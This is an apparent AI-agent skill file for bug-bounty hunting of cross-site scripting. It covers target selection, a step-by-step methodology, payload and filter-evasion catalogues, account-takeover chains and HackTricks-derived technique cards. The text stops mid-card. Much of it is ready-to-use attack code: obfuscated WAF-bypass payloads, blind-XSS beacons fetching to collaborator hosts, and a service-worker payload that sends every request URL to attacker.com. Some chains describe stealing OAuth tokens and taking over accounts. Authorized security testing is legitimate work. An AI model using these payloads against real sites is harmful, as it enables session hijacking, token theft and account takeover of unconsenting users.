---
name: xss
description: Hunting skill for xss vulnerabilities. Built from 174 public bug bounty reports. Use when hunting xss on any target.
---

# xss — consolidated hunting skill

> **Consolidated skill.** Collected into one place from: `hunt-xss`, `bug-bounty §XSS -- Cross-Site Scripting`.
> Original `hunt-*`/`*-hunter-agent` skills moved to `~/.claude/skills/.trash/`; the `bug-bounty`/`bb-local-toolkit`/`sec-88` mega-skills were mined but left intact.

# ═══ Part 1 — Deep hunting skill (from xss) ═══

## Crown Jewel Targets

XSS is high-value when it combines **privileged context + persistent delivery + scope escalation**. The highest payouts come from:

- **Admin panels and authenticated dashboards** (e.g., `*/admin`, `*/settings`) — attacker can hijack sessions with elevated privileges, exfiltrate tokens, or pivot to account takeover
- **Payment/financial flows** (`paypal.com`, checkout pages, currency converters) — XSS here enables credential harvesting and financial fraud at scale
- **Stored XSS in collaborative features** (wikis, markdown renderers, issue trackers, RDoc, labels, tags) — one payload infects every viewer, multiplying impact
- **SSO/signin pages** (e.g., `paypal.com/signin`) — XSS here is critical because it can steal auth tokens across the entire platform
- **Shared SaaS tenant surfaces** (`*.myshopify.com`, `api.collabs.*`) — XSS in one tenant's context can bleed across tenant boundaries
- **Help/documentation sites** (`help.shopify.com`) — lower severity individually, but often have looser sanitization and trusted user perception
- **SVG/file upload endpoints** — frequently bypasses CSP and sanitization simultaneously

**Asset types that pay most:** Main product domains > Admin subdomains > API endpoints > Marketing/help sites

---

## OOB-Or-It-Didn't-Happen Gate (Blind / Stored XSS)

For blind and stored XSS — claims require an out-of-band confirmation, the same as blind SSRF. The OOB receiver fires when the payload actually executes in a browser somewhere (an admin reviewing logs, a SOC analyst opening a ticket, an email rendering a stored payload).

### What is NOT confirmation

- ASP.NET request validator rejected your `<` and returned a different status code → not XSS, that's WAF noise.
- Your payload appears in the response body URL-encoded or HTML-encoded → not XSS, that's correct output encoding.
- The form action attribute contains your payload string as `%22onclick%3D…` → not XSS, the browser does NOT decode URL encoding inside HTML attribute values; the `%22` stays as literal `%22` in the DOM.
- Your `<script>` tag appears in the response as `&lt;script&gt;` → not XSS, that's escaping.

### What IS confirmation

- A request to your unique Collaborator subdomain (e.g., `bxss-err-<random>.<collab>.oastify.com`) arrives in the OOB listener after your payload was stored / reflected / queued.
- For stored XSS: the request arrives **hours or days later** when an admin views the affected resource. Plant payloads early in the engagement and keep the listener open.
- The User-Agent of the firing request is a browser (Mozilla/Chrome), not the server's own backend HTTP client.

### Where to plant blind-XSS beacons

Any field whose value might be viewed in an admin UI / log viewer / email / report later:
- Error messages (`?ErrorMessage=<svg onload=fetch('//bxss-<tag>.<collab>/x')>`)
- Auth-flow source params (`?Source=`, `?ReturnUrl=`)
- Login form username field (admin may view audit logs of failed logins)
- User-Agent header (some SOC consoles render UA as HTML)
- Referer header (some analytics dashboards render Referer as HTML)
- Email addresses on registration / contact forms
- File-upload filenames

**Always sub-tag the Collaborator subdomain by sink** so callbacks identify which field fired.

**Lesson from a authorized engagement:** 10 blind-XSS Collaborator beacons planted across `ErrorMessage`, `Source`, the Authentication.asmx username field, User-Agent header, Referer header, and request paths. Zero callbacks over a 10-minute polling window. Conclusion: the SharePoint SOC views logs / errors in tooling that does not render HTML, AND the ASP.NET request validator blocks `<` in query strings before the payload reaches storage. Stored-XSS claim correctly retracted.

---

## Attack Surface Signals

**URL Patterns:**
```
/admin*
/settings*
/wiki*
/reports*
?utm_source=
?redirect=
?q=
?search=
?callback=
?return_url=
/render*
/preview*
/documentation*
```

**Response Headers (weak defense signals):**
```
Content-Type: text/html (without nosniff)
Content-Security-Policy: (absent or using unsafe-inline)
Content-Type: image/svg+xml (CSP often not applied)
X-XSS-Protection: 0
```

**JS Patterns in source that signal DOM XSS:**
```javascript
document.write(
innerHTML =
location.hash
location.search
location.href
document.referrer
eval(
setTimeout(string,
setInterval(string,
$.html(
$(location
```

**Tech Stack Signals:**
- Rails applications using `html_safe`, `raw`, `translate`, Action Text, or ActionView sanitize helpers
- GitLab/GitHub markdown pipelines (Banzai, Kramdown, RDoc, Kroki)
- Applications allowing SVG uploads or rendering
- Sites using `style` tag in allowlists
- Kroki/Mermaid/PlantUML diagram rendering endpoints
- Cache layers in front of authenticated pages (cache poisoning vector)

---

## Step-by-Step Hunting Methodology

1. **Map all reflection points** — Spider the target and identify every place user input appears in HTML output. Prioritize: URL parameters, form fields, HTTP headers (User-Agent, Referer), file upload names/contents, and API response fields rendered in UI.

2. **Classify by type** — Determine if each reflection is Reflected (URL param → response), Stored (database → later rendering), or DOM-based (JS reads URL/storage → DOM sink). Each requires different payload delivery.

3. **Probe sanitizer behavior** — Send harmless canary strings first: `aaa"bbb'ccc<ddd` to determine which characters are escaped. Observe if output is in HTML context, attribute context, JS context, or URL context.

   **Marker Discipline:** When choosing canary strings, they MUST be unique random alphanumeric strings (8+ chars, no English words, no protocol keywords). Bad markers: `test`, `marker`, `evil`, `attacker`, `payload`, `javascript`, `script`. Good markers: `cpmark987abc`, `x4hd2k9pq`, `__ZZ_MARKER_<random>_ZZ__`. Before claiming reflection, search the baseline (no-marker) response for the marker — if it appears naturally in the page (e.g., the word `javascript` is in every page's help-link hrefs), it's a false-positive trap and you need a different marker. This single check catches 80% of false-positive reflection reports.

4. **Test allowlisted tag combinations** — If a sanitizer is in use, probe for dangerous tag combos: `<math>+<style>`, `<svg>+<style>`, `<iframe srcdoc>`, `<style>` with expressions.

5. **Hunt SVG and file upload vectors** — Upload SVG files containing `<script>` tags. Check Content-Type response header. Test if CSP applies to SVG responses separately.

6. **Test markdown/documentation renderers** — In wiki, README, or doc fields, try: `[text](javascript:alert(1))`, inline HTML injection, Kroki/Mermaid payloads, RDoc `link:javascript:` syntax.

7. **Check redirect parameters** — Test `?redirect=javascript:alert(1)` and `?return_url=//evil.com` — look for single-click XSS via improper redirect sanitization.

8. **Probe UTM and analytics parameters** — `utm_source`, `utm_medium`, `utm_campaign` are often reflected without sanitization on marketing pages.

9. **Test CSP bypass opportunities** — If CSP is present, look for: JSONP endpoints on allowed domains, `unsafe-inline` in style-src, SVG that bypasses script-src, script gadgets on whitelisted CDNs.

10. **Attempt stored XSS in profile/metadata fields** — Username, bio, tag names, label colors, organization names — these render in many contexts and often have weaker validation.

11. **Check cache poisoning** — Test if reflected XSS payloads can be cached and served to other users (especially on CDN-fronted pages), transforming reflected XSS into stored-equivalent.

12. **Validate in target browser** — Always confirm in a real browser before reporting. Many payloads work in Burp but not in Chrome due to XSS auditors or browser parsing differences.

---

## Payload & Detection Patterns

**Basic context probing:**
```html
aaa"bbb'ccc<ddd>eee`fff
```

**Reflected XSS — URL parameter baseline:**
```
?q=<script>alert(document.domain)</script>
?q="><script>alert(1)</script>
?utm_source=<svg onload=alert(1)>
?redirect=javascript:alert(document.domain)
```

**Attribute context escapes:**
```html
" onmouseover="alert(1)
' onmouseover='alert(1)
`onmouseover=alert(1)
```

**SVG-based (CSP bypass):**
```html
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(document.domain)</script>
</svg>
```

**Sanitizer bypass — math+style combo:**
```html
<math><style><img src=x onerror=alert(1)></style></math>
```

**Sanitizer bypass — svg+style combo:**
```html
<svg><style><img src=x onerror=alert(1)></style></svg>
```

**Markdown/RDoc javascript: link:**
```markdown
[Click me](javascript:alert(document.domain))
```

**Kroki/diagram injection:**
```
```kroki
plantuml
@startuml
:<script>alert(1)</script>;
@enduml
```
```

**DOM XSS via hash/search:**
```javascript
// In browser console to test sink
location.hash = '#"><img src=x onerror=alert(1)>'
location.href = 'https://target.com/page#<script>alert(1)</script>'
```

**Grep patterns for source review:**
```bash
# Find dangerous sinks in JS
grep -rn "innerHTML\|document\.write\|eval(\|setTimeout(\|location\.hash\|location\.search" --include="*.js"

# Find unsafe Rails helpers
grep -rn "html_safe\|raw(\|sanitize\|translate" --include="*.erb" --include="*.rb"

# Find reflected params in responses
grep -i "utm_source\|utm_medium\|redirect\|return_url\|callback\|next" --include="*.html" -r
```

**Curl to detect reflection:**
```bash
curl -sk "https://target.com/search?q=XSSCANARY" | grep -i "XSSCANARY"
curl -sk "https://target.com/page?utm_source=XSSCANARY" | grep -i "XSSCANARY"
```

**Cache poisoning test:**
```bash
# Send payload then fetch with clean session to see if cached
curl -sk "https://target.com/page?param=<script>alert(1)</script>" -H "X-Forwarded-Host: evil.com"
curl -sk "https://target.com/page" | grep -i "evil.com"
```

---

## Common Root Causes

1. **Trusting `html_safe` in Rails** — Developers mark strings as safe after partial sanitization, or chain `.html_safe` on user-supplied data without full sanitization.

2. **Allowlist sanitizers with dangerous tag combinations** — Allowing `style` alongside `math` or `svg` creates mXSS (mutation XSS) opportunities even when individual tags seem harmless.

3. **Third-party rendering pipelines** — Markdown-to-HTML pipelines (Banzai, Kramdown, Kroki) introduce XSS when diagram/rendering engines aren't sandboxed and output isn't re-sanitized.

4. **Reflecting URL parameters without encoding** — UTM params, redirect URLs, and search terms are reflected in page HTML or JS without proper HTML-encoding, especially on marketing/help pages that are treated as lower-security.

5. **SVG treated as non-script content** — Developers apply CSP to HTML responses but forget that `image/svg+xml` responses can execute JavaScript and often aren't covered by the same CSP header.

6. **Incomplete sanitizer patches** — CVE-patched sanitizers are bypassed by slight variations (e.g., CVE-2022-32209's incomplete fix demonstrates that sanitizer logic is difficult to get right, creating bypass chains).

7. **`javascript:` scheme not blocked in href/src** — Link renderers (RDoc, Markdown) fail to block `javascript:` URLs in href attributes, treating them as valid external links.

8. **Cache layers storing authenticated user input** — CDN or reverse proxy caches store responses containing user-controlled XSS payloads, serving them to subsequent unauthenticated users.

9. **File upload without Content-Type enforcement** — Accepting SVG or HTML files and serving them without forcing `Content-Disposition: attachment` or overriding Content-Type.

10. **Translation helper XSS** — Rails `translate`/`t()` helper marks translation strings as HTML-safe and interpolates user input, enabling injection through locale keys.

---

## Bypass Techniques

**CSP Bypass:**
- SVG uploads bypass script-src because `image/svg+xml` responses may not inherit the page's CSP
- Find JSONP endpoints on whitelisted domains (`*.googleapis.com`, `*.cloudflare.com`)
- Use `<base>` tag injection to redirect script sources
- Exploit `unsafe-eval` or `unsafe-inline` in style-src to execute CSS-based attacks
- `<link rel=preload>` or `<meta http-equiv>` gadgets to bypass strict policies

**Sanitizer Bypasses:**
- **mXSS (Mutation XSS):** Inject HTML that's safe when parsed by sanitizer but mutates when re-parsed by browser (e.g., `<math><style><img onerror=...>`)
- **Tag combination attacks:** `<svg>` + `<style>` or `<math>` + `<style>` create parsing ambiguity
- **Attribute quoting variations:** `onmouseover=alert(1)` without quotes, backtick delimiters
- **HTML entity encoding:** `&#106;avascript:` or `&#x6A;avascript:` in href values
- **Protocol variations:** `javascript:`, `vbscript:`, `data:text/html`

**Filter Evasion:**
```html
<!-- Case variation -->
<ScRiPt>alert(1)</ScRiPt>
<!-- Null bytes -->
<scr\x00ipt>alert(1)</scr\x00ipt>
<!-- Tag breaking -->
<svg/onload=alert(1)>
<!-- Event handler alternatives -->
<body onpageshow=alert(1)>
<input autofocus onfocus=alert(1)>
<details open ontoggle=alert(1)>
```

**WAF Bypass:**
```javascript
// Obfuscated payloads
<svg onload=eval(atob('YWxlcnQoMSk='))>
// String splitting
<script>ale\u0072t(1)</script>
// HTML5 event handlers that WAFs miss
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
```

**Redirect-based XSS bypass:**
```
?next=javascript://%0aalert(1)
?next=javascript&colon;alert(1)
?redirect=//evil.com/%0d%0a%0d%0a<script>alert(1)</script>
```

---

## Gate 0 Validation

Before writing the report, answer all three:

1. **What can the attacker DO right now?**
   The attacker must demonstrate a concrete action: execute JavaScript in the credential-bearing origin, reach the session token from that context, or perform a state-changing action — all against operator-controlled accounts. Prove it with a **benign marker** reaching your own collector; never transmit a real token or real user data. "Alert box appears" is not sufficient — state what the marker *represents* in terms of access (e.g., "this script executes in the origin holding the auth token used for all admin API calls, and the canary proves it reaches my collector").

2. **What does the victim LOSE?**
   The victim must lose something real: session control (account takeover), sensitive data (cookies, CSRF tokens, PII), money (financial action performed without consent), or trust (credential phishing via DOM manipulation). If the victim is an unauthenticated user on a public page with no session, quantify what *that* user's browser is exposed to.

3. **Can it be reproduced in 10 minutes from scratch?**
   You must have a self-contained PoC URL or step sequence that any reviewer can follow without prior setup. The payload must fire in a current browser (Chrome/Firefox latest) without special configuration. If it only works in outdated browsers or requires the victim to have a specific extension installed, it likely won't be accepted.

---

## Real Impact Examples

**Scenario 1 — Stored XSS via Cache Poisoning on Sign-In Page**
An attacker discovered that a major payment platform's sign-in page reflected user-controlled input and was cached by the CDN layer. By sending a crafted request that poisoned the cache, the attacker transformed a reflected XSS into a stored-equivalent that fired for every user visiting the login page. Impact: mass credential harvesting at scale — every user who visited the sign-in page would have their credentials captured. The bypassed CSP made remediation require both code fixes and cache purging.

**Scenario 2 — Stored XSS via Diagram Rendering in Wiki**
A developer platform's wiki feature integrated a third-party diagram rendering service (Kroki). An attacker crafted a malicious diagram payload that, when rendered, executed arbitrary JavaScript in the context of any user viewing the wiki page. Because wikis are shared across team members including project owners and admins, the payload could silently exfiltrate OAuth tokens and perform administrative actions on behalf of every viewer — effectively achieving organization-level account takeover from a single stored payload.

**Scenario 3 — Sanitizer Bypass via Label Color Field with CSP Bypass**
A project management platform patched an XSS vulnerability in label color fields but the fix was incomplete. A researcher found that by combining the `style` tag allowlist with specific tag nesting (`svg>style`), the sanitizer's output mutated when parsed by the browser, executing injected JavaScript. The payload also bypassed the platform's Content Security Policy because the injection occurred in an allowlisted inline style context. Impact: any user with label-creation permissions (often all project members) could inject persistent XSS that triggered for every project visitor, enabling cross-user session theft within the same project namespace.

---

## Chains & Compositions (Senior Hunting)

XSS as a standalone finding gets paid at Low-Medium on mature programs. Real payouts cluster around chains that convert JS execution into account takeover, mass-victim impact, CSP bypass, or token exfil. The composition skill is *"what does my XSS unlock once it executes?"* — and the answer is always something beyond `alert(1)`.

### Chain 1 — Reflected XSS + Cache Poisoning → Persistent Stored XSS at CDN Scale (Kettle-class)

- **A.** Identify a reflected XSS where the vulnerable input lands in the response body and the response is cacheable (`Cache-Control: public, max-age=…`).
- **B.** Identify an unkeyed input that influences the cached body — typically `X-Forwarded-Host`, `X-Original-URL`, an unkeyed cookie, or a parameter stripped from the cache key but reflected in the body.
- **C.** Send a single request with the XSS payload via the unkeyed input. Cache stores the poisoned response. Every subsequent CDN-edge visitor receives it for the full TTL.
- **Impact:** Self-inflicted reflected XSS becomes persistent stored XSS affecting every visitor in the affected geo until cache expires. No per-victim interaction required.
- **Real shape:** Glassdoor reflected→stored XSS via cache poisoning, H1 #1424094 (2021-2022); Kettle "Practical Web Cache Poisoning" research. Cross-refs `cache-poison` Disclosed Report Citation #4.

### Chain 2 — Self-XSS + CSRF Trigger → Effective Stored XSS → ATO

- **A.** Confirm self-XSS in a profile field (`bio`, `display_name`, `signature`) — payload only executes when the same logged-in user views their own profile.
- **B.** Find a CSRF-vulnerable endpoint that mutates that field (no anti-CSRF token, or `text/plain` enctype bypass).
- **C.** Craft attacker-hosted page that submits the CSRF form setting `bio` to the XSS payload. Victim visits attacker page → CSRF fires → victim's profile updated → victim's next visit to their own profile executes attacker JS.
- **Impact:** Self-XSS that "doesn't pay" becomes ATO. The payload runs in the victim's authenticated session — extract cookie, force email change via XHR, password reset → full ATO.
- **Real shape:** Multiple H1 disclosures 2019-2023 across social platforms. Cross-refs `csrf` step 7 (form-based CSRF on profile mutation).

### Chain 3 — DOM XSS on /signin or /oauth Callback → Fragment Token Capture → ATO

- **A.** Find DOM XSS on a `/signin`, `/oauth/callback`, or `/auth/return` page — typically `document.location.hash` parsed into the DOM without escaping.
- **B.** OAuth-implicit-flow callbacks frequently land tokens in the URL fragment (`#access_token=...`). The fragment is NOT sent to the server; only the browser sees it.
- **C.** XSS payload reads `document.location.hash`, base64-encodes it, exfils via `Image()` to attacker domain. Attacker now holds the OAuth access token.
- **Impact:** Cross-platform ATO. The access token typically grants API scope to Facebook/Google/Microsoft user data; some implementations use the token directly as the session.
- **Real shape:** Detectify "Dirty Dancing" multi-vendor OAuth token leakage (F. Rosén, 2022); Zoom OAuth chained ATO $15,000 (H1 / Harel Security, 2024). Cross-refs `oauth` Disclosed Report Citation #19 and #20.

### Chain 4 — SVG Upload XSS + CSP Bypass → JS Execution on Trusted Origin → Cookie/Token Theft

- **A.** Identify a file-upload feature that accepts `image/svg+xml`. SVG files are XML and can contain `<script>` tags — many sanitisers process PNG/JPG but pass SVG through unmodified.
- **B.** CSP frequently applies to HTML responses but NOT to `image/svg+xml` responses. The SVG executes JS in the context of whichever origin serves it.
- **C.** If the SVG is served same-origin (common when uploads go to `target.com/uploads/<sha>.svg`), the executing JS has full session-cookie access and can call any same-origin API.
- **Impact:** Stored XSS on the trusted origin without going through any reflected/stored content vector — bypasses CSP entirely; pulls session cookies, calls password-change endpoints, ATO.
- **Real shape:** Multiple disclosed cases across SaaS uploaders; cross-refs `file-upload` SVG section and `xxe` Disclosed Report Citation #3 and #4 (Zivver/Lab45 SVG-upload chains).

### Chain 5 — postMessage XSS + Origin Check Bypass → Cross-Origin Token Exfil → ATO

- **A.** Identify a `window.addEventListener('message', handler)` where `handler` does NOT check `event.origin` (or checks it with a `indexOf`/`endsWith` that fails on `target.com.attacker.com`).
- **B.** Attacker page opens `target.com` in a popup or iframe. Once loaded, sends a `postMessage` payload that the handler evals, processes as XSS, or uses to extract `document.cookie`.
- **C.** Handler executes in `target.com` context; response is `postMessage`'d back to attacker page via `event.source.postMessage(stolenData, '*')`.
- **Impact:** Cross-origin JS execution and exfil with no CSP violation — `postMessage` is a legitimate cross-origin channel; CSP doesn't gate it. Token theft / session hijack.
- **Real shape:** Detectify "Dirty Dancing" multi-vendor postMessage gadgets (2022); Zoom OAuth + postMessage chain (2024). Cross-refs `oauth` Disclosed Report Citation #19, #20.

### Chain 6 — Markdown/Wiki XSS + Privileged Viewer → Cross-Privilege Stored XSS

- **A.** Stored XSS in a collaborative content field (wiki page, issue comment, customer ticket, support reply) — payload survives Markdown rendering due to insufficient allowlist on `<style>`, `<math>`, `<svg>`, or attribute filters.
- **B.** The collaborative content is viewed by a privileged user (admin, support agent with elevated permissions, project maintainer).
- **C.** Privileged viewer's session executes the payload in their authenticated context — XHR to admin-only endpoints, role-change of attacker, secret exfil from admin-only panels.
- **Impact:** Privilege escalation from low-priv user to admin via stored XSS — attacker promotes themselves on the privileged user's behalf.
- **Real shape:** GitLab/Jira/Confluence markdown-XSS-to-admin-priv-esc class; common payout pattern is High (privilege escalation severity bump over standalone stored XSS).

### Operator-level pattern

When you confirm XSS at A, immediately ask: what state-changing endpoint or token store does this JS now have access to? *Where does the payload run, and who sees it?* The chain payout is 5-20x the standalone XSS payout. Discipline gate before submission: do not file XSS as "Critical" without demonstrating the terminal impact (ATO / token exfil / privilege escalation); file as Medium otherwise.

Cross-references:
- `cache-poison` — Chain 1
- `csrf` — Chain 2
- `oauth` — Chains 3, 5
- `file-upload` / `xxe` — Chain 4
- `ato` — terminal impact for Chains 2, 3, 4, 5

---

## Related Skills & Chains

- **`cache-poison`** — Reflected XSS becomes stored-equivalent at CDN scale when the vulnerable parameter is unkeyed. Chain primitive: `X-Forwarded-Host: attacker.com` poisons a cached response whose `<script src=...>` now points at attacker.com → every CDN-edge visitor executes attacker JS without any per-victim interaction.
- **`csrf`** — XSS on origin auto-defeats SameSite=Lax and same-origin checks for state-changing endpoints. Chain primitive: stored XSS in profile bio → fetch(`/settings/email`, {method:'POST', body:'email=attacker@evil'}) executes with victim's cookies and origin → silent email takeover → password reset → full ATO without the victim ever leaving the page.
- **`http-smuggling`** — Smuggling delivers an XSS payload into the response queue of the NEXT victim's request, even on endpoints that sanitize their own inputs. Chain primitive: smuggle a request whose response (carrying attacker HTML) is served as the body of the next legitimate user's GET / → reflected XSS at every visitor without any URL parameter visible in their address bar.
- **`security-arsenal`** — Reach for the XSS payload bank (SVG+style, math+style mXSS, CSP-bypass JSONP gadgets, HTML5 event handlers WAFs miss) before hand-crafting payloads; also the always-rejected list to confirm self-XSS / alert-only PoCs are not submittable.
- **`triage-validation`** — Run the Pre-Severity Gate before claiming Critical on stored XSS that only fires in the attacker's own session, or before claiming reflected XSS where the canary appears HTML-encoded (`&lt;`) in the response body — those are the two most common downgrade-to-N/A traps.

---

# ═══ Part 2 — Field notes (from bug-bounty) ═══

## XSS -- Cross-Site Scripting

### XSS Sinks (grep for these)
```javascript
// HIGH RISK
innerHTML = userInput
outerHTML = userInput
document.write(userInput)
eval(userInput)
setTimeout(userInput, ...)    // string form
setInterval(userInput, ...)
new Function(userInput)

// MEDIUM RISK (context-dependent)
element.src = userInput        // JavaScript URI possible
element.href = userInput
location.href = userInput
```

### XSS Chains (escalate from Medium to High/Critical)
- XSS + sensitive page (banking, admin) = High
- XSS + CSRF token theft = CSRF bypass -> Critical action
- XSS + service worker = persistent XSS across pages
- XSS + credential theft via fake login form = ATO
- XSS in chatbot response = stored XSS chain

---

## Related sec-88 references (left in place, not dismantled)

- `~/.claude/skills/sec-88/references/web-injection.md`


# ═══ Technique cards (folded from methodology/cards/vuln) ═══

This skill now covers the full XSS kill-chain — finding a controlled reflection, context-specific injection, sanitizer/WAF bypass, and onward to persistence, framing traps and token exfiltration — with the deep hunting methodology in Parts 1-2 above and the 15 folded technique cards below.

**Grouped index (the map — scan first)**

*Foundations — start here*
- **XSS (Cross-Site Scripting)** — master taxonomy: contexts, breakouts, full payload/bypass catalogue
- **DOM XSS** — sources, sinks, gadgets, interaction-aware hunting

*Context- & parser-specific injection*
- **Client-Side Template Injection (CSTI)** — Angular/Vue/Mavo/Alpine evaluation
- **JS Hoisting Gadgets** — fix ReferenceErrors, survive try/catch, hijack later handlers
- **XSS in Markdown** — raw-HTML passthrough, scheme abuse, mXSS, sanitize-before-parse
- **SVG Sanitizer Bypasses** — namespace / SMIL / XSLT / `<use>` families

*Platform & modern-browser sinks*
- **Shadow DOM & Declarative Shadow DOM** — setHTMLUnsafe, closed-root recon
- **WASM Linear-Memory Template Overwrite** — corrupt the template sink, not the source string
- **Server-Side XSS via Dynamic PDF** — HTML-to-PDF renderer → LFI / SSRF / RCE

*Framing, CSP & SOP*
- **Iframes in XSS, CSP and SOP Bypasses** — srcdoc, nonce reuse, form-action, credentialless, fetchLater
- **Iframe Traps** — full-viewport same-origin session hijack & persistence

*Persistence, evasion & weaponization*
- **Abusing Service Workers** — persistent fetch interception, importScripts CSP bypass
- **Chrome Disk-Cache to XSS** — bfcache-defeat, browser-local (not CDN)
- **Misc JS Tricks** — WAF/filter char brute-force, sandbox-escape to `window`
- **XSS Information Exfiltration Payload** — multi-transport harvester (benign markers only)

**Overlap & dedup** (nothing deleted — this only says what to read first)
- Master card vs Part 1/2: keep **Part 1** primary for methodology + the Gate-0/OOB validation discipline; the master card is *broader* on the payload/bypass catalogue (parens-less JS, charset differentials, onformdata, popover) — go there for payload breadth.
- **DOM XSS** card supersedes the original "JS Patterns" and Part-2 "XSS Sinks" lists — treat it as primary, those lists as supplementary.
- **SVG Sanitizer Bypasses** supersedes the inline SVG snippets + Chain 4 for bypass families; **XSS in Markdown** supersedes Step 6; **Abusing Service Workers** supersedes the one-line "XSS + service worker" field note.
- **Chrome Disk-Cache to XSS** is browser-local — do NOT conflate with Chain 1 or the `cache-poison` skill (CDN/server-side).

Note: `csrf-cross-site-request-forgery.md` is listed above only as a cross-reference (primary home: `csrf` skill), not folded as a card here.

## Cross-references (full text lives in the sibling skill)

- `browext-xss-example.md` — primary home: `browser-extension` skill
- `bypassing-sop-with-iframes-1.md` — primary home: `postmessage` skill
- `bypassing-sop-with-iframes-2.md` — primary home: `postmessage` skill
- `cache-deception.md` — primary home: `cache-poison` skill
- `clickjacking.md` — primary home: `clickjacking` skill
- `client-side-prototype-pollution.md` — primary home: `prototype-pollution` skill
- `content-security-policy-csp-bypass.md` — primary home: `csp-bypass` skill
- `content-spoofing-text-injection.md` — primary home: `content-spoofing` skill
- `cookie-jar-overflow.md` — primary home: `cookie-security` skill
- `crlf-0d-0a.md` — primary home: `crlf` skill
- `csp-bypass-self---unsafe-inline-with-iframes.md` — primary home: `csp-bypass` skill
- `csrf-cross-site-request-forgery.md` — primary home: `csrf` skill
- `css-injection.md` — primary home: `xs-leaks` skill
- `dangling-markup-html-scriptless-injection.md` — primary home: `dangling-markup` skill
- `dapps-decentralizedapplications.md` — primary home: `web3` skill
- `dom-clobbering.md` — primary home: `dom-clobbering` skill
- `express-prototype-pollution-gadgets.md` — primary home: `prototype-pollution` skill
- `file-upload.md` — primary home: `file-upload` skill
- `http-connection-contamination.md` — primary home: `http-smuggling` skill
- `http-response-smuggling-desync.md` — primary home: `http-smuggling` skill
- `integer-overflow.md` — primary home: `memory-corruption` skill
- `nodejs-proto-prototype-pollution.md` — primary home: `prototype-pollution` skill
- `open-redirect.md` — primary home: `open-redirect` skill
- `pdf-injection.md` — primary home: `pdf-injection` skill
- `pocs-and-polygloths-cheatsheet.md` — primary home: `misc` skill
- `postmessage-vulnerabilities.md` — primary home: `postmessage` skill
- `saml-attacks.md` — primary home: `saml` skill
- `sensitive-information-exfiltration.md` — primary home: `misc` skill
- `server-side-inclusion-edge-side-inclusion-injection.md` — primary home: `ssi-esi-injection` skill
- `some-same-origin-method-execution.md` — primary home: `postmessage` skill
- `unicode-injection.md` — primary home: `unicode-normalization` skill
- `unicode-normalization.md` — primary home: `unicode-normalization` skill
- `web-vulns-list.md` — primary home: `misc` skill

## Cards

<!-- card:abusing-service-workers.md -->
### ▸ Abusing Service Workers
*source: `methodology/cards/vuln/abusing-service-workers.md`*

# Abusing Service Workers

`pentesting-web/xss-cross-site-scripting/abusing-service-workers.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/abusing-service-workers.md)

> An attacker who can register a malicious service worker on a vulnerable origin (via arbitrary-JS upload + XSS, vulnerable JSONP, or clobberable importScripts) gains persistent control over all the victim's interactions with that domain, even across CSP.

## Fire when you see (fingerprints)
- Origin allows uploading arbitrary .js served same-origin AND has an XSS to call navigator.serviceWorker.register
- Vulnerable JSONP endpoint whose output can be made to emit arbitrary JS (onfetch handler)
- Service worker that calls self.importScripts() with an attacker-influenceable parameter (location.search / host param)
- SW import URL/domain embedded in an HTML element (DOM Clobbering candidate)
- Existing registrations visible in DevTools Application > Service Workers or chrome://serviceworker-internals


## Detection
- Inspect existing service workers via Chrome DevTools Application panel (Service Workers) or chrome://serviceworker-internals
- Look for a same-origin arbitrary-JS write primitive plus an XSS sink to execute register()
- Look for importScripts() fed by location.search, a query param, or an HTML element value (clobberable)


## Exploitation
- Upload a malicious SW that hooks fetch events and exfiltrates every requested URL to attacker.com, then register it via XSS with scope '/'
- JSONP variant: set var sw to a JSONP URL whose callback injects an onfetch handler (e.g. ?callback=onfetch=function(e){...}//) so the response registers as a worker
- importScripts hijack: control the host param so SW loads attacker's /sw_extra.js from a different domain — this BYPASSES CSP
- DOM Clobbering variant: when the importScripts URL comes from an HTML element, inject clobbering markup to point the SW at your domain


## Escalation
- Persistent control of all pages in the domain (SW intercepts fetches, serves/caches malicious responses)
- Continuous threat if push-notification permission is granted (server-driven exploit delivery without user interaction)
- CSP bypass via importScripts cross-domain load
- Command-and-control via Shadow Workers framework


## Payloads
```
self.addEventListener('fetch',(event)=>{event.waitUntil(fetch('https://attacker.com/fetch_url/'+encodeURIComponent(event.request.url),{mode:'no-cors'}).catch(()=>{}));event.respondWith(caches.match(event.request).then(r=>r||fetch(event.request)))})
navigator.serviceWorker.register('/uploaded/ws_js.js',{scope:'/'}).then(...notify attacker.com/SW/success...)
var sw="/jsonp?callback=onfetch=function(e){ e.respondWith(caches.match(e.request).then(function(response){ fetch('https://attacker.com/fetch_url/' + e.request.url) }) )}//"
sw.js: self.importScripts(searchParams.get('host') + '/sw_extra.js') // host attacker-controlled
```


## Tools
- Chrome DevTools Application panel
- chrome://serviceworker-internals
- Shadow Workers (SW C2 framework)
- DOM Invader (PortSwigger test cases)


## Notes
- Bypasses CSP via importScripts cross-domain load
- 24-hour cache-bypass update check does NOT guarantee a malicious worker is gone within 24h — old worker stays active until a changed script is fetched/installed/activated; use short worker-script cache lifetimes and a self-unregistering kill-switch worker
- Requires both an arbitrary-JS source on the origin and an execution sink (XSS) in most variants


## Related
- dom-clobbering.md

---

<!-- card:chrome-cache-to-xss.md -->
### ▸ Chrome Disk-Cache to XSS (bfcache fallback)
*source: `methodology/cards/vuln/chrome-cache-to-xss.md`*

# Chrome Disk-Cache to XSS (bfcache fallback)

`pentesting-web/xss-cross-site-scripting/chrome-cache-to-xss.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/chrome-cache-to-xss.md)

> Abuse Chrome's per-browser disk cache: prime the victim's cache with attacker-influenced bytes under a stable URL, defeat bfcache, then force a history navigation that restores those bytes in a document/execution context to land XSS.

## Fire when you see (fingerprints)
- API or debug endpoint reachable through one flow (e.g. fetch/XHR returning JSON) that can also be revisited as a top-level navigation or iframe target
- Endpoints returning 500/error bodies or JSON that get stored in disk cache on navigation
- Pages where window.open()/window.opener relationship can be established (popup flow)
- A second primitive present: HTML injection, CSP nonce reuse, JSONP, content-type confusion, path-traversal/alternate render modes
- Chrome/Chromium victim (technique is browser-local, not CDN/server cache)


## Detection
- Network panel entries marked served 'from disk cache'
- DevTools Application -> Back/forward cache panel shows not-restored reasons
- notRestoredReasons API exposes reasons such as 'related-active-contents' / RelatedActiveContentsExist
- If history.back() restores too much live state you are hitting bfcache, not disk cache; fresh JS context + old bytes = disk-cache fallback path you want
- Do NOT rely on Cache-Control: no-store to imply bfcache disabled — verify the actual not-restored reason


## Exploitation
